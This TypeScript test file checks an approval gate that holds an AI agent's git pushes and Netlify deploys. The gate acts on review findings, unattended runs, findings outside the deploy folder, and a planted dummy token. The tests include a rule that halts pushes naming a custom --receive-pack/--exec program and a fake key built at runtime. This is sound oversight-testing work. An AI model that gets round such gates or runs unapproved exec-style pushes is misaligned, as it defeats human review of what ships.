    f.set = changeSet("fp-benign", { parts: [], unknown: [{ label: "git push origin main", cwd: "/repo", reason: "git push --dry-run failed: could not read Username" }] });
    const events: ServerEvent[] = [];
    expect((await requireApprovalPhase(ctx({ sessionId: session("Power"), callContext: "cron", events }))).kind).toBe("continue");
    expect(f.reviews).toBe(0);
    expect(cards(events)).toEqual([]);
  });

  it("a push refused as able to go somewhere the review cannot see still needs the user's yes", async () => {
    const f = fake(GREEN);
    f.set = changeSet("fp-unsafe", { parts: [], unknown: [{ label: "git push origin main", cwd: "/repo", reason: "the push names a custom --receive-pack/--exec program, which a dry run would execute; not run before approval", unsafe: true }] });
    expect((await requireApprovalPhase(ctx({ sessionId: session("Autonomous"), callContext: "cron" }))).kind).toBe("halt");
    expect(f.reviews).toBe(0);
  });

  it("a RED finding still blocks it", async () => {
    fake(RED);
    expect((await requireApprovalPhase(ctx({ sessionId: session("Autonomous"), callContext: "cron" }))).kind).toBe("halt");
  });
});

// One changed email was held on findings in another app of the same repository,
// and the agent was sent to fix those first (2027-01-01).
describe("findings in files outside the folder a deploy runs in", () => {
  const DEPLOY = "cd apps/landing && netlify deploy --prod";
  const at = (severity: "red" | "amber", location: string) => ({ severity, location, problem: `problem in ${location}`, why: "w", fix: "f" });
  const OUT = "apps/api/src/session.ts:4";
  const IN = "apps/landing/index.html:2";
  function deploys(findings: Array<ReturnType<typeof at>>, more: Partial<ChangeSet> = {}): Fake {
    const f = fake({ opId: "op_outside", parsed: { ok: true, verdict: findings.some((x) => x.severity === "red") ? "RED" : "AMBER", findings } }, `fp-outside-${++seq}`);
    const base = changeSet(f.fingerprint);
    f.set = { ...base, parts: [{
      ...base.parts[0], kind: "deploy", label: "netlify deploy", refs: undefined, includesWorkingTree: true, runsIn: "apps/landing",
      files: ["apps/api/src/session.ts", "apps/landing/index.html"].map((path) => ({ status: "M", path })),
    }], ...more };
    return f;
  }
  const run = async (answer?: boolean, over: { callContext?: CallContext; operationId?: string; sessionId?: string } = {}) => {
    const events: ServerEvent[] = [];
    const c = { ...ctx({ sessionId: over.sessionId ?? session("Autonomous"), command: DEPLOY, answer, events, callContext: over.callContext }), operationId: over.operationId ?? `op-outside-${++seq}` } as ToolCallContext;
    return { kind: (await requireApprovalPhase(c)).kind, c, events };
  };

  it("red only there: no fix round, one card that says so, and a yes ships it on the record", async () => {
    deploys([at("red", OUT)]);
    const { kind, c, events } = await run(true);
    expect(kind).toBe("continue");
    const [card, ...more] = cards(events);
    expect(more).toEqual([]);
    expect(card.rememberable).toBe(false);
    expect(card.context).toContain("only in files outside apps/landing");
    expect(card.preview).toMatchObject({ status: "RED", overrideLabel: "Deploy anyway", findings: [{ problem: expect.stringContaining("may not be part of this deploy") }] });
    expect(getSharedAuditTrail(laxDir).getRecent(5).some((e) => e.event === "publish_review_overridden" && e.sessionId === c.sessionId)).toBe(true);
  });

  it("red only there: a no, and a run nobody watches, stop it, and nobody is told to change those files", async () => {
    deploys([at("red", OUT)]);
    for (const { kind, c } of [await run(false), await run(undefined, { callContext: "cron" })]) {
      expect(kind).toBe("halt");
      expect(lastText(c)).toContain("Change nothing for it now; tell the user");
      expect(lastText(c)).not.toMatch(/Fix every/);
    }
  });

  it("red in the folder too: the fix round comes as ever, for that one", async () => {
    deploys([at("red", OUT), at("red", IN)]);
    const { kind, c, events } = await run();
    expect(kind).toBe("halt");
    expect(cards(events)).toEqual([]);
    expect(lastText(c)).toContain("Fix round 1 of 2");
    expect(lastText(c)).toContain("1 of these is in a file outside apps/landing");
  });

  it("amber only there holds nothing and leaves no follow-up; amber in the folder holds once", async () => {
    const { settlePublishFollowUps } = await import("./publish-follow-ups-settle.js");
    const f = deploys([at("amber", OUT)]);
    f.set!.parts[0].repoRoot = "/repo-outside";
    const { kind, c } = await run();
    expect(kind).toBe("continue");
    c.result = { content: "deployed" };
    attachPublishReviewNote(c);
    expect(lastText(c)).toContain("may be no part of what ships");
    await settlePublishFollowUps(c);
    expect(openPublishFollowUps(["/repo-outside"])).toEqual([]);

    deploys([at("amber", OUT), at("amber", IN)]);
    expect((await run()).kind).toBe("halt");
  });

  it("amber in the folder is fixed first, and then the red outside it asks", async () => {
    const f = deploys([at("red", OUT), at("amber", IN)]);
    const over = { operationId: "op-outside-both", sessionId: session("Autonomous") };
    const first = await run(true, over);
    expect(first.kind).toBe("halt");
    expect(lastText(first.c)).toMatch(/^NOT RUN YET/);
    f.set = { ...f.set!, fingerprint: "fp-outside-both-2" };
    const second = await run(true, over);
    expect(second.kind).toBe("continue");
    expect(cards(second.events)).toHaveLength(1);
  });

  it.each([
    ["a push in the same call sends that file", { parts: (p: ChangeSet["parts"][0]) => [p, { ...p, kind: "git-push" as const, label: "git push", runsIn: undefined }] }, OUT],
    ["the command names that folder too", { parts: (p: ChangeSet["parts"][0]) => [{ ...p, alsoFrom: ["apps/api"] }] }, OUT],
    ["the deploy runs at the top of its repository", { parts: (p: ChangeSet["parts"][0]) => [{ ...p, runsIn: undefined }] }, OUT],
    ["the location is none of the changed files", { parts: (p: ChangeSet["parts"][0]) => [p] }, "index.html:2"],
    ["a folder's name only starts the same", { parts: (p: ChangeSet["parts"][0]) => [{ ...p, runsIn: "apps/land", files: [{ status: "M", path: "apps/land/a.ts" }] }] }, "apps/land/a.ts:1"],
  ])("sent back to be fixed, as ever, when %s", async (_when, over, location) => {
    const f = deploys([at("red", location)]);
    f.set = { ...f.set!, parts: over.parts(f.set!.parts[0]) };
    const { kind, c } = await run();
    expect(kind).toBe("halt");
    expect(lastText(c)).toContain("Fix round 1 of 2");
  });

  it("a red verdict that lists no red finding is not read as one from outside", async () => {
    const f = deploys([at("amber", OUT)]);
    f.next = { opId: "op_outside", parsed: { ok: true, verdict: "RED", findings: [at("amber", OUT)] } };
    expect(lastText((await run()).c)).toContain("Fix round 1 of 2");
  });
});

// A key in what would ship is a finding of its own (publish-key-findings.ts),
// whatever the model's review said: the same RED path decides.
describe("a key in the change — RED whatever the review said", () => {
  // Assembled at runtime so the repo's own scanners do not flag this file.
  const KEY = `ghp_${"abcdefghijklmnopqrstuvwxyz1234567890"}`;
  function withKeyInDiff(f: Fake): void {
    const base = changeSet(f.fingerprint);
    f.set = { ...base, parts: [{ ...base.parts[0], files: [{ status: "A", path: ".env" }], fileDiffs: [{ path: ".env", text: `--- /dev/null\n+++ b/.env\n@@ -0,0 +1,1 @@\n+API_TOKEN=${KEY}` }] }] };
  }

  it("a GREEN review under the most permissive profile still asks, naming the file and line, key masked", async () => {
    withKeyInDiff(fake(GREEN));
    const events: ServerEvent[] = [];
    const c = ctx({ sessionId: session("Autonomous"), answer: true, events });
    expect((await requireApprovalPhase(c)).kind).toBe("continue");
    const [card] = cards(events);
    expect(card.preview).toMatchObject({ kind: "publish-review", status: "RED", overrideLabel: "Push anyway", findings: [expect.objectContaining({ severity: "red", location: ".env:1" })] });
    expect(JSON.stringify(card)).toContain("API_TOKEN=");
    expect(JSON.stringify(card.preview)).not.toContain(KEY);
  });

  it("unattended: blocked, no card", async () => {
    withKeyInDiff(fake(GREEN));
    const events: ServerEvent[] = [];
    const c = ctx({ sessionId: session("Autonomous"), callContext: "cron", events });
    expect((await requireApprovalPhase(c)).kind).toBe("halt");
    expect(cards(events)).toEqual([]);
    expect(lastText(c)).toContain(".env:1");
    expect(lastText(c)).toContain("unattended run, so nobody can override it");
  });
});
